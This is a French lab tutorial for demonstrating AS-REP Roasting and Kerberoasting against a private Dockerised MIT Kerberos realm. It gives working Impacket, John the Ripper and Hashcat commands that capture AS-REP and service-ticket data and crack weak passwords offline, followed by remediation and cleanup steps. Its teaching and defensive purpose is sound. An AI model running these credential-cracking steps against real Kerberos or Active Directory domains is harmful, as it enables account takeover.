# Guide 2 — Démontrer AS-REP Roasting et Kerberoasting sur MIT Kerberos

> **Périmètre strict :** laboratoire privé `LAB.TEST` fourni dans ce dépôt, avec des comptes créés expressément pour le TP. Ne pas exécuter ces tests contre un domaine ou des comptes tiers. Les données récupérées peuvent contenir des credentials utilisables : elles sont conservées **localement**, jamais versionnées.
>
> **Départ :** hôte Debian 12/13 vierge, puis clonage du dépôt. Le guide inclut la préparation minimale du KDC, l'installation des outils d'audit, les deux cassages hors ligne, l'interprétation, les corrections et le nettoyage.

## 0. Ce que montrent les deux expériences

| Test | Compte de laboratoire | Conditions étudiées | Outils et résultat visé |
|---|---|---|---|
| **AS-REP Roasting** | `asrep-demo@LAB.TEST` | Préauthentification désactivée ; mot de passe faible | Impacket `GetNPUsers.py` obtient une AS-REP ; John Jumbo ou Hashcat teste un dictionnaire et retrouve le mot de passe fictif. |
| **Kerberoasting** | `roast/weak.lab.test@LAB.TEST` | Clé de service dérivée d'un mot de passe faible | `kvno` demande un ticket ; `get_tgs_hash.py` extrait la partie chiffrée ; Hashcat teste des candidats hors ligne. |

**Important :** nous ne « cassons » ni AES-256 ni la clé aléatoire du vrai service `HTTP/app.lab.test`. Nous essayons de retrouver un **mot de passe humain faible** utilisé pour dériver une clé Kerberos. Les fichiers d'entrée de John/Hashcat sont des données de tickets chiffrés, pas des mots de passe déjà hachés au sens d'une base de mots de passe classique.

## 1. Préparer l'hôte Debian et cloner le dépôt

Sur une Debian neuve :

```bash
sudo apt update
sudo apt install -y ca-certificates curl git unzip openssl \
  python3 build-essential libssl-dev zlib1g-dev libgmp-dev libbz2-dev
```

Installer Docker Engine et Compose depuis le dépôt officiel (ne pas répéter si `sudo docker info` fonctionne déjà) :

```bash
sudo install -m 0755 -d /etc/apt/keyrings
sudo curl -fsSL https://download.docker.com/linux/debian/gpg \
  -o /etc/apt/keyrings/docker.asc
sudo chmod a+r /etc/apt/keyrings/docker.asc
sudo tee /etc/apt/sources.list.d/docker.sources >/dev/null <<EOF_DOCKER
Types: deb
URIs: https://download.docker.com/linux/debian
Suites: $(. /etc/os-release && echo "$VERSION_CODENAME")
Components: stable
Architectures: $(dpkg --print-architecture)
Signed-By: /etc/apt/keyrings/docker.asc
EOF_DOCKER
sudo apt update
sudo apt install -y docker-ce docker-ce-cli containerd.io \
  docker-buildx-plugin docker-compose-plugin
sudo systemctl enable --now docker
sudo docker run --rm hello-world
```

Sur WSL2, si `systemctl` n'est pas disponible, activer `systemd` dans Debian ou utiliser Docker Desktop avec l'intégration WSL. Référence : https://docs.docker.com/engine/install/debian/.

Cloner (remplacer `URL_DU_DEPOT`) :

```bash
cd ~
git clone URL_DU_DEPOT Implementation-kerberos
cd ~/Implementation-kerberos/Docker_comparison_deployment/kerberos-lab
pwd
```

**Toutes les commandes suivantes qui utilisent `$PWD/audit/out` partent de ce dossier `kerberos-lab/`.** Ne pas les lancer depuis `audit/out/` : Docker monterait un mauvais chemin.

L'arborescence d'audit prise en charge est l'une des deux variantes suivantes ; elles effectuent le même type de conversion AES :

```text
kerberos-lab/
├── compose.yaml
├── app/ ca/ config/ kdc/
└── audit/
    ├── Dockerfile
    ├── get_tgs_hash.py
    ├── convert_asrep.py       # Variante avec hash_formats.py
    ├── hash_formats.py        # Si convert_asrep.py est présent
    ├── test_formats.py        # Si présent, tests de formats sans KDC
    │       OU
    ├── fix_asrep_aes.py       # Variante avec un convertisseur autonome
    └── out/                  # Sorties locales non versionnées
```

Vérifier la présence des scripts :

```bash
test -f compose.yaml && test -f audit/Dockerfile && test -f audit/get_tgs_hash.py
if [ -f audit/convert_asrep.py ]; then
  echo 'Convertisseur AS-REP : convert_asrep.py'
elif [ -f audit/fix_asrep_aes.py ]; then
  echo 'Convertisseur AS-REP : fix_asrep_aes.py'
else
  echo 'ERREUR : aucun convertisseur AS-REP dans audit/' >&2
  exit 1
fi
```

Ne pas poursuivre si le dossier `audit/` n'a pas été ajouté au dépôt. Le rôle des scripts est expliqué à la section 4.

## 2. Initialiser le KDC sur une installation neuve

**Cette section est obligatoire si les certificats, les principaux et la base KDC n'existent pas encore.** Pour un guide détaillé de TLS, mTLS et PKINIT, voir [Guide 1](GUIDE-01-MIT-KERBEROS-TLS.md).

Créer les dossiers ignorés par Git :

```bash
cd ~/Implementation-kerberos/Docker_comparison_deployment/kerberos-lab
mkdir -p pki secrets/keytabs backups audit/out
sudo docker compose --profile pki config --services
```

Générer la CA et les certificats **avant** de lancer les services (les montages `pki/...` sont déjà déclarés dans Compose) :

```bash
sudo docker compose --profile pki build ca
sudo docker compose --profile pki run --rm --no-deps ca /scripts/init-ca.sh
sudo docker compose --profile pki run --rm --no-deps ca /scripts/issue-certs.sh
```

`init-ca.sh` crée `pki/private/ca.key` et `pki/trust/ca.crt` ; `issue-certs.sh` crée les quatre paires TLS/PKINIT. La phrase de passe de la CA doit rester privée. Ces scripts sont à exécuter **une seule fois**, pas à chaque démarrage.

Construire les images et initialiser la base KDC **une seule fois** :

```bash
sudo docker compose build kdc app client
sudo docker compose run --rm --no-deps kdc kdb5_util create -s
sudo docker compose up -d kdc
sudo docker compose ps
sudo docker compose logs --tail=40 kdc
```

Créer Alice et le service applicatif, avec sa keytab :

```bash
sudo docker compose exec kdc kadmin.local -q 'addprinc +requires_preauth alice'
sudo docker compose exec kdc kadmin.local -q 'addprinc -randkey HTTP/app.lab.test'
sudo docker compose exec kdc kadmin.local -q \
  'ktadd -k /exports/http.keytab HTTP/app.lab.test'
sudo docker compose exec kdc chown 10001:10001 /exports/http.keytab
sudo docker compose exec kdc chmod 0400 /exports/http.keytab
```

Ne pas répéter `kdb5_util create -s` ou `ktadd` sur une installation existante : ces commandes sont réservées à l'initialisation et peuvent détruire ou désynchroniser les credentials.

Démarrer TLS simple, puis vérifier qu'Alice accède au service :

```bash
sudo env REQUIRE_MTLS=0 TLS_CLIENT_CERT=0 \
  docker compose up -d app client
sudo docker compose exec client kinit alice@LAB.TEST
sudo docker compose exec client python3 client.py
```

Résultat attendu : `"statut": "AUTORISE"`. Si ce test échoue, vérifier `sudo docker compose logs --tail=50 kdc app` avant de lancer les attaques. Les attaques nécessitent **le KDC** ; TLS est surtout utilisé ici pour vérifier que l'infrastructure de départ est saine.

Si le KDC est déjà installé : **ignorer les commandes de génération et de création ci-dessus** et démarrer uniquement les services existants :

```bash
sudo docker compose up -d kdc app client
```

Le réseau Compose est nommé `mit-kerberos-lab_labnet` d'après `name: mit-kerberos-lab` dans `compose.yaml`. Il est `internal: true` : les outils sur l'hôte ne peuvent pas toujours joindre directement `kdc.lab.test` ; nous exécuterons Impacket dans ce réseau via Docker.

## 3. Installer les outils d'audit depuis zéro

### 3.1 Installer Hashcat et OpenCL

Sur Debian hôte :

```bash
sudo apt update
sudo apt install -y hashcat pocl-opencl-icd
hashcat --version
hashcat -I
```

- `hashcat` effectue les essais **hors ligne** de mots de passe candidats.
- `pocl-opencl-icd` peut fournir un périphérique OpenCL CPU lorsqu'aucun GPU compatible n'est disponible.
- `hashcat -I` liste les appareils détectés. Un échec ici est un problème d'environnement CPU/GPU, **pas** de Kerberos.

Vérifier les modes nécessaires :

```bash
hashcat --help | grep -E '19600|19700|32100|32200' || true
```

| Mode Hashcat | Contenu |
|---|---|
| `19600` | Ticket de service Kerberos AES128 (etype 17). |
| `19700` | Ticket de service Kerberos AES256 (etype 18). |
| `32100` | AS-REP Kerberos AES128 (si pris en charge par la version). |
| `32200` | AS-REP Kerberos AES256 (si pris en charge par la version). |

**Ne pas utiliser les modes RC4** (`13100` ou `18200`) sur un ticket AES17/18. Le KDC de ce laboratoire est configuré pour AES dans `config/kdc.conf`.

### 3.2 Installer John the Ripper Jumbo pour AS-REP AES

La version `john` standard de certaines distributions ne fournit pas tous les formats Kerberos AES. Construire la branche Jumbo :

```bash
mkdir -p ~/outils-kerberos
cd ~/outils-kerberos
git clone --depth 1 --branch bleeding-jumbo \
  https://github.com/openwall/john.git
cd john/src
./configure
make -j"$(nproc)"
~/outils-kerberos/john/run/john --list=formats | grep -i krb5asrep
```

Le programme se trouve dans `~/outils-kerberos/john/run/john`. Si le `grep` ne trouve pas `krb5asrep`, examiner la compilation avant de poursuivre.

### 3.3 Construire le conteneur Impacket

```bash
cd ~/Implementation-kerberos/Docker_comparison_deployment/kerberos-lab
sudo docker build -t kerberos-audit:lab ./audit
sudo docker run --rm --network none kerberos-audit:lab \
  python -c 'import impacket; print("Impacket disponible")'
sudo docker run --rm --network none kerberos-audit:lab GetNPUsers.py -h
```

Le Dockerfile d'audit fournit Python et Impacket, et copie les scripts Python de `audit/` dans `/opt/audit/`. Le conteneur de l'audit n'a **aucune clé du KDC** et n'a pas besoin de rester en fonctionnement.

Si `audit/test_formats.py` existe, lancer les tests sans réseau :

```bash
if [ -f audit/test_formats.py ]; then
  python3 audit/test_formats.py
fi
```

**Après avoir changé un script copié par `audit/Dockerfile`, reconstruire `kerberos-audit:lab`**. Modifier un fichier sur l'hôte ne met pas à jour sa copie déjà intégrée dans l'image.

### 3.4 Préparer le dictionnaire fictif

```bash
cd ~/Implementation-kerberos/Docker_comparison_deployment/kerberos-lab
mkdir -p audit/out
cat > audit/out/mots-lab.txt <<'EOF_MOTS'
password
azerty
admin123
Kerberos2026!
Roast2026!
EOF_MOTS
chmod 600 audit/out/mots-lab.txt
```

Les deux mots de passe de ce TP y figurent volontairement. Dans un audit réel, ne jamais stocker de mots de passe en clair dans Git. Vérifier que `audit/.gitignore` ignore `out/` ou ses fichiers :

```bash
git check-ignore audit/out/mots-lab.txt || true
```

## 4. Comprendre les scripts Python de `audit/`

**`audit/convert_asrep.py`** (ou **`audit/fix_asrep_aes.py`**, selon le dépôt) : ne contacte pas le KDC et ne casse aucun mot de passe. Il lit `asrep.raw` issu de GetNPUsers, reconstitue le champ chiffré AES et sépare la somme de contrôle (12 octets à la fin) du reste des données. Dans la variante `convert_asrep.py`, le module **`hash_formats.py`** construit les représentations adaptées à John et Hashcat.

Le format récent d'Impacket 0.13.1 est :

```text
$krb5asrep$18$asrep-demo$LAB.TEST$HEX_PARTIE_1$HEX_PARTIE_2
```

`str.split('$')` produit **sept champs** en comptant le champ vide initial. Si un vieux convertisseur ne reconnaît que cinq champs, il affichera « Format non AES 17/18 » malgré une collecte correcte. Vérifier que la variante `fix_asrep_aes.py` reconnaît bien `len(fields) == 7`.

**`audit/get_tgs_hash.py`** : lit un fichier `ccache` MIT Kerberos avec `impacket.krb5.ccache.CCache`, trouve le ticket associé au principal de service de test, décode la structure ASN.1 (`Ticket`), puis récupère `enc-part` (`etype` et `cipher`) pour produire un format de ticket destiné à Hashcat. Le script ne découvre aucun mot de passe à lui seul.

**`audit/test_formats.py`**, lorsqu'il existe : valide localement les conversions des données AES au moyen de chaînes **synthétiques**. Ce test n'établit pas à lui seul que le cassage du ticket réel réussira ; un type de chiffrement, un sel ou une version de logiciel différent peuvent nécessiter une adaptation.

## 5. Démonstration A — AS-REP Roasting

### 5.1 Créer un utilisateur de test sans préauthentification

Depuis la racine `kerberos-lab/` :

```bash
sudo docker compose exec kdc kadmin.local -q 'addprinc asrep-demo'
```

Saisir **`Kerberos2026!`** pour ce compte fictif ; puis :

```bash
sudo docker compose exec kdc kadmin.local -q \
  'modprinc -requires_preauth asrep-demo'
sudo docker compose exec kdc kadmin.local -q \
  'getprinc asrep-demo'
```

`-requires_preauth` **retire** la condition `REQUIRES_PRE_AUTH`. Dans cette configuration, le KDC peut délivrer une AS-REP sans preuve préalable de possession du mot de passe de ce principal. Ne pas appliquer cet attribut à Alice ni à un compte réel.

### 5.2 Créer la liste des comptes et vérifier le montage Docker

```bash
cd ~/Implementation-kerberos/Docker_comparison_deployment/kerberos-lab
printf 'asrep-demo\n' > audit/out/users.txt
sudo docker run --rm --network none \
  -v "$PWD/audit/out:/work" \
  kerberos-audit:lab ls -l /work/users.txt
```

La seconde commande prouve que le fichier local est visible sous `/work/users.txt` dans le conteneur. **Erreur courante :** si tu es dans `audit/out/` et montes `$PWD/audit/out`, tu désignes par erreur `audit/out/audit/out`.

### 5.3 Collecter l'AS-REP avec Impacket

```bash
sudo docker run --rm \
  --network mit-kerberos-lab_labnet \
  -v "$PWD/audit/out:/work" \
  kerberos-audit:lab \
  GetNPUsers.py LAB.TEST/ \
    -no-pass \
    -usersfile /work/users.txt \
    -dc-ip kdc.lab.test \
    -format hashcat \
    -outputfile /work/asrep.raw
```

Explications :

| Élément | Pourquoi |
|---|---|
| `--network mit-kerberos-lab_labnet` | Donne accès au KDC sur le réseau Docker privé. |
| `-v "$PWD/audit/out:/work"` | Stocke les sorties dans `audit/out` sur l'hôte Debian. |
| `GetNPUsers.py` | Envoie une demande AS au KDC pour les utilisateurs spécifiés. |
| `LAB.TEST/` | Realm Kerberos ciblé. |
| `-no-pass` | Aucun mot de passe n'est fourni à la collecte. |
| `-usersfile` | Limite le test au seul compte de démonstration ; aucun annuaire LDAP requis. |
| `-dc-ip` | Adresse résoluble du KDC depuis le réseau Docker. |
| `-outputfile` | Enregistre l'AS-REP pour une analyse hors ligne. |

Vérifier la sortie :

```bash
ls -lh audit/out/asrep.raw
cut -c 1-75 audit/out/asrep.raw
```

Attendu : un début de ligne comme `$krb5asrep$18$asrep-demo$LAB.TEST$...` (ou `17` pour AES128). Le `18` désigne AES256, **pas** un type de hash de mot de passe.

### 5.4 Convertir le résultat pour John ou Hashcat

**Si le dépôt possède `audit/convert_asrep.py`** (variante avec `hash_formats.py`) :

```bash
sudo docker run --rm --network none \
  -v "$PWD/audit/out:/work" \
  kerberos-audit:lab \
  python /opt/audit/convert_asrep.py \
    /work/asrep.raw /work/asrep.john /work/asrep.hashcat
```

La commande produit **deux fichiers**, adaptés à John Jumbo et à Hashcat AES moderne.

**Si le dépôt possède uniquement `audit/fix_asrep_aes.py`** (variante autonome) :

```bash
python3 audit/fix_asrep_aes.py \
  audit/out/asrep.raw audit/out/asrep.john
```

Ce script doit prendre en charge le découpage **à sept champs** d'Impacket. Le lancer directement avec Python hôte ne nécessite pas de reconstruire l'image Docker. Il produit seulement la variante John.

Vérifier :

```bash
ls -lh audit/out/asrep.john
cut -c 1-55 audit/out/asrep.john
```

La ligne John AES256 doit commencer par `$krb5asrep$18$LAB.TESTasrep-demo$...`. Si `asrep.raw` existe mais que la conversion ne fonctionne pas, le problème vient du **format attendu par le script**, pas nécessairement de la préauthentification ou du KDC.

### 5.5 Tester les mots de passe avec John Jumbo

```bash
~/outils-kerberos/john/run/john \
  --format=krb5asrep \
  --wordlist=audit/out/mots-lab.txt \
  audit/out/asrep.john

~/outils-kerberos/john/run/john \
  --show --format=krb5asrep \
  audit/out/asrep.john
```

- `--format=krb5asrep` choisit l'analyse des réponses Kerberos AS-REP.
- `--wordlist` donne les mots de passe candidats **locaux**.
- `asrep.john` contient les données chiffrées acquises à l'étape 5.3.
- `--show` affiche les résultats déjà retrouvés par John.

**Résultat visé : `Kerberos2026!`**, à condition que ce soit bien le mot de passe choisi, que le sel attendu corresponde à celui utilisé par le KDC et que John reconnaisse le format. Si le mot de passe n'est pas retrouvé, vérifier d'abord `getprinc asrep-demo`, le dictionnaire et la structure de `asrep.john`.

### 5.6 Variante Hashcat pour AS-REP AES (si disponible)

Si le programme `convert_asrep.py` a créé `asrep.hashcat` **et** que `hashcat --help` indique le mode `32200` :

```bash
hashcat -m 32200 -a 0 \
  audit/out/asrep.hashcat audit/out/mots-lab.txt \
  --potfile-path "$PWD/audit/out/hashcat-asrep.pot"

hashcat -m 32200 --show \
  audit/out/asrep.hashcat \
  --potfile-path "$PWD/audit/out/hashcat-asrep.pot"
```

Pour un etype **17**, le mode correspondant est `32100`. Selon la version de Hashcat dans Debian, ces modes peuvent manquer ; **utiliser John Jumbo** dans ce cas. Si aucun périphérique n'est reconnu, consulter `hashcat -I` et ajuster CPU/GPU.

### 5.7 Corriger, puis refaire le test négatif

```bash
sudo docker compose exec kdc kadmin.local -q \
  'modprinc +requires_preauth asrep-demo'
sudo docker compose exec kdc kadmin.local -q \
  'getprinc asrep-demo'
```

Le principal doit désormais avoir l'attribut `REQUIRES_PRE_AUTH`. Réessayer GetNPUsers en choisissant un **nouveau** fichier de sortie (`/work/asrep-apres.raw`) et constater l'exigence de préauthentification : la collecte sans mot de passe ne devrait plus obtenir une AS-REP exploitable.

**Limite de la correction :** remettre la préauthentification ne rend pas les anciennes AS-REP capturées inutilisables pour un dictionnaire hors ligne. Changer aussi le mot de passe faible du principal de laboratoire si l'on conserve le compte.

## 6. Démonstration B — Kerberoasting

### 6.1 Créer un service distinct avec un secret faible

Ne **pas** toucher à `HTTP/app.lab.test`, dont la clé est créée avec `-randkey`. Créer à la place :

```bash
cd ~/Implementation-kerberos/Docker_comparison_deployment/kerberos-lab
sudo docker compose exec kdc kadmin.local -q \
  'addprinc roast/weak.lab.test'
```

Saisir **`Roast2026!`**. Ce principal sert seulement de cible de ticket ; aucun processus serveur réel n'a besoin de lui être associé.

### 6.2 Obtenir un TGT d'Alice, puis un ticket pour le service

```bash
sudo docker compose exec client kdestroy
sudo docker compose exec client kinit alice@LAB.TEST
sudo docker compose exec client kvno roast/weak.lab.test@LAB.TEST
sudo docker compose exec client klist -e
```

- `kdestroy` supprime le cache normal du client pour éviter de réutiliser un ancien ticket.
- `kinit` obtient un TGT pour Alice après authentification.
- `kvno` demande au TGS un ticket pour `roast/weak.lab.test@LAB.TEST` ; le service lui-même n'a pas besoin de répondre.
- `klist -e` vérifie la présence du TGT et du ticket de service, et affiche leurs types de chiffrement.

### 6.3 Copier le cache Kerberos hors du conteneur

```bash
sudo docker compose cp \
  client:/tmp/krb5cc_client \
  ./audit/out/roast.ccache
ls -lh audit/out/roast.ccache
```

`roast.ccache` contient aussi des **credentials utilisables d'Alice** ; ne pas le publier, partager ou laisser sur un poste non protégé. Le chemin `/tmp/krb5cc_client` est défini par `KRB5CCNAME` dans `compose.yaml`.

### 6.4 Extraire la partie chiffrée du ticket de service

```bash
sudo docker run --rm --network none \
  -v "$PWD/audit/out:/work" \
  kerberos-audit:lab \
  python /opt/audit/get_tgs_hash.py \
    /work/roast.ccache \
    roast/weak.lab.test@LAB.TEST \
    /work/roast.hash
```

Le script :

1. Lit les entrées du fichier ccache via `CCache.loadFile()`.
2. Sélectionne **uniquement** `roast/weak.lab.test@LAB.TEST` (et pas `krbtgt/...`).
3. Décode le ticket ASN.1 et accède à `ticket['enc-part']`.
4. Récupère `etype` et `cipher`, puis isole les 12 octets de somme de contrôle AES.
5. Enregistre une ligne au format Hashcat dans `roast.hash`.

Attendu : une indication `etype=18, mode Hashcat=19700` (ou `etype=17, mode Hashcat=19600`). Le script ne révèle pas le secret, il **prépare le matériel cryptographique** à tester hors ligne. Il présume le sel MIT standard pour ce principal ; si la clé utilise un sel personnalisé, la récupération par dictionnaire peut échouer malgré un mot de passe présent dans la liste.

### 6.5 Retrouver le mot de passe du service avec Hashcat

Vérifier le mode affiché à l'étape 6.4 et le dictionnaire :

```bash
grep -Fx 'Roast2026!' audit/out/mots-lab.txt
hashcat -I
```

Pour AES256 (`etype=18`) :

```bash
hashcat -m 19700 -a 0 \
  audit/out/roast.hash audit/out/mots-lab.txt \
  --potfile-path "$PWD/audit/out/hashcat-tgs.pot"

hashcat -m 19700 --show \
  audit/out/roast.hash \
  --potfile-path "$PWD/audit/out/hashcat-tgs.pot"
```

- `-m 19700` : TGS AES256, remplacer par **`19600`** si `etype=17`.
- `-a 0` : attaque par dictionnaire.
- `--potfile-path` : fichier local des résultats de cassage ; ne pas versionner.
- Si besoin de forcer OpenCL CPU : ajouter `-D 1` à la commande de cassage **uniquement** si `hashcat -I` montre un périphérique CPU utilisable.

**Résultat visé : `Roast2026!`**. Si Hashcat refuse le format, vérifier la sortie `roast.hash`, l'etype et le mode au lieu de basculer artificiellement vers RC4.

### 6.6 Corriger la clé faible du service

Remplacer la clé faible du **seul principal de test** par une clé aléatoire :

```bash
sudo docker compose exec kdc kadmin.local -q \
  'cpw -randkey roast/weak.lab.test'
```

L'ancien mot de passe `Roast2026!` ne produit alors plus la clé courante du service. Les anciens tickets et hashes ne doivent pas être confondus avec les nouvelles clés. Pour un vrai service, cette rotation nécessiterait aussi la mise à jour des keytabs associées ; notre principal de test ne possède pas de service actif.

## 7. Tableau de validation pour un rapport ou une soutenance

| Étape | Preuve à montrer | Interprétation |
|---|---|---|
| KDC initialisé | `docker compose ps`, accès Alice `AUTORISE` | Base et application Kerberos opérationnelles. |
| Préauthentification retirée | `getprinc asrep-demo` | Configuration de test vulnérable. |
| Collecte AS-REP | Préfixe `$krb5asrep$18$...` de `asrep.raw` | Données AS récupérées **sans mot de passe**. |
| John/Hashcat AS-REP | Mot de passe de test retrouvé | Essais hors ligne possibles sur le secret faible. |
| Préauthentification réactivée | `getprinc` avec `REQUIRES_PRE_AUTH` | La même collecte non authentifiée doit échouer. |
| Ticket de service | `kvno`, `klist -e` | Ticket TGS obtenu par un client authentifié. |
| Hashcat TGS | `Roast2026!` retrouvé | Secret de service faible susceptible de dictionnaire. |
| Rotation `-randkey` | Nouveau kvno / ticket après rotation | La clé du service n'est plus dérivée du mot de passe faible. |

Ne pas afficher les véritables clés privées ni les caches dans les captures de soutenance. Afficher des sorties abrégées suffit à prouver le fonctionnement.

## 8. Dépannage

| Erreur | Cause probable et contrôle |
|---|---|
| `permission denied /var/run/docker.sock` | Utiliser `sudo docker ...` ou configurer correctement l'accès au daemon. |
| `network mit-kerberos-lab_labnet not found` | Lancer `sudo docker compose up -d kdc` et contrôler `sudo docker network ls`. |
| `/work/users.txt: No such file` | Faire `cd .../kerberos-lab` **avant** `-v "$PWD/audit/out:/work"`. Vérifier `audit/out/users.txt`. |
| `KDC_ERR_C_PRINCIPAL_UNKNOWN` | Le principal `asrep-demo` n'existe pas dans `LAB.TEST`. Vérifier `getprinc`. |
| `KDC_ERR_PREAUTH_REQUIRED` | Le principal exige la préauthentification ; vérifier les attributs avant l'attaque de test. |
| AS-REP visible, convertisseur « format non AES » | La sortie Impacket possède sept champs ; mettre à disposition une version du convertisseur acceptant ce format. |
| `No password hashes loaded` (John) | Vérifier le format AES John, le module `krb5asrep` et le contenu du fichier converti. |
| John ou Hashcat « Exhausted », aucun mot de passe retrouvé | Vérifier le dictionnaire, le mot de passe réellement choisi, le type AES et le sel du principal. |
| `Token length exception` / `Separator unmatched` (Hashcat) | Le fichier `roast.hash` n'est pas dans la représentation attendue par le mode sélectionné. |
| `Ticket ... absent du cache` | Refaire `kinit`, `kvno`, `klist -e`, puis `docker compose cp`. |
| `hashcat -I` ne trouve rien | Installer/configurer l'OpenCL CPU ou GPU, indépendamment de Kerberos. |
| Modification Python non prise en compte | `sudo docker build -t kerberos-audit:lab ./audit` pour reconstruire l'image. |
| GSSAPI `No credentials were supplied` | Réexécuter `kinit alice@LAB.TEST` dans le conteneur client. |

## 9. Remise en état et nettoyage

Réactiver la préauthentification **avant** tout autre nettoyage si le compte est encore présent :

```bash
cd ~/Implementation-kerberos/Docker_comparison_deployment/kerberos-lab
sudo docker compose exec kdc kadmin.local -q \
  'modprinc +requires_preauth asrep-demo'
```

Si les deux principaux servent exclusivement au TP, les supprimer :

```bash
sudo docker compose exec kdc kadmin.local -q \
  'delprinc -force asrep-demo'
sudo docker compose exec kdc kadmin.local -q \
  'delprinc -force roast/weak.lab.test'
```

Détruire le cache actuel du client et supprimer les artefacts sensibles :

```bash
sudo docker compose exec client kdestroy
sudo rm -f audit/out/asrep.raw audit/out/asrep.john \
  audit/out/asrep.hashcat audit/out/asrep-apres.raw \
  audit/out/roast.ccache audit/out/roast.hash \
  audit/out/hashcat-asrep.pot audit/out/hashcat-tgs.pot \
  audit/out/users.txt
```

Arrêter les conteneurs en conservant la base KDC :

```bash
sudo docker compose down
```

**Ne jamais lancer `docker compose down -v`** si la base doit être conservée. Ne pas pousser `pki/`, `secrets/`, `backups/` ou `audit/out/` vers GitHub.

### Références techniques

- MIT Kerberos V5 : https://web.mit.edu/kerberos/krb5-latest/doc/
- Impacket : https://github.com/fortra/impacket
- John Jumbo : https://github.com/openwall/john
- Hashcat : https://hashcat.net/wiki/doku.php?id=hashcat
- Formats Kerberos Hashcat : https://hashcat.net/wiki/doku.php?id=example_hashes
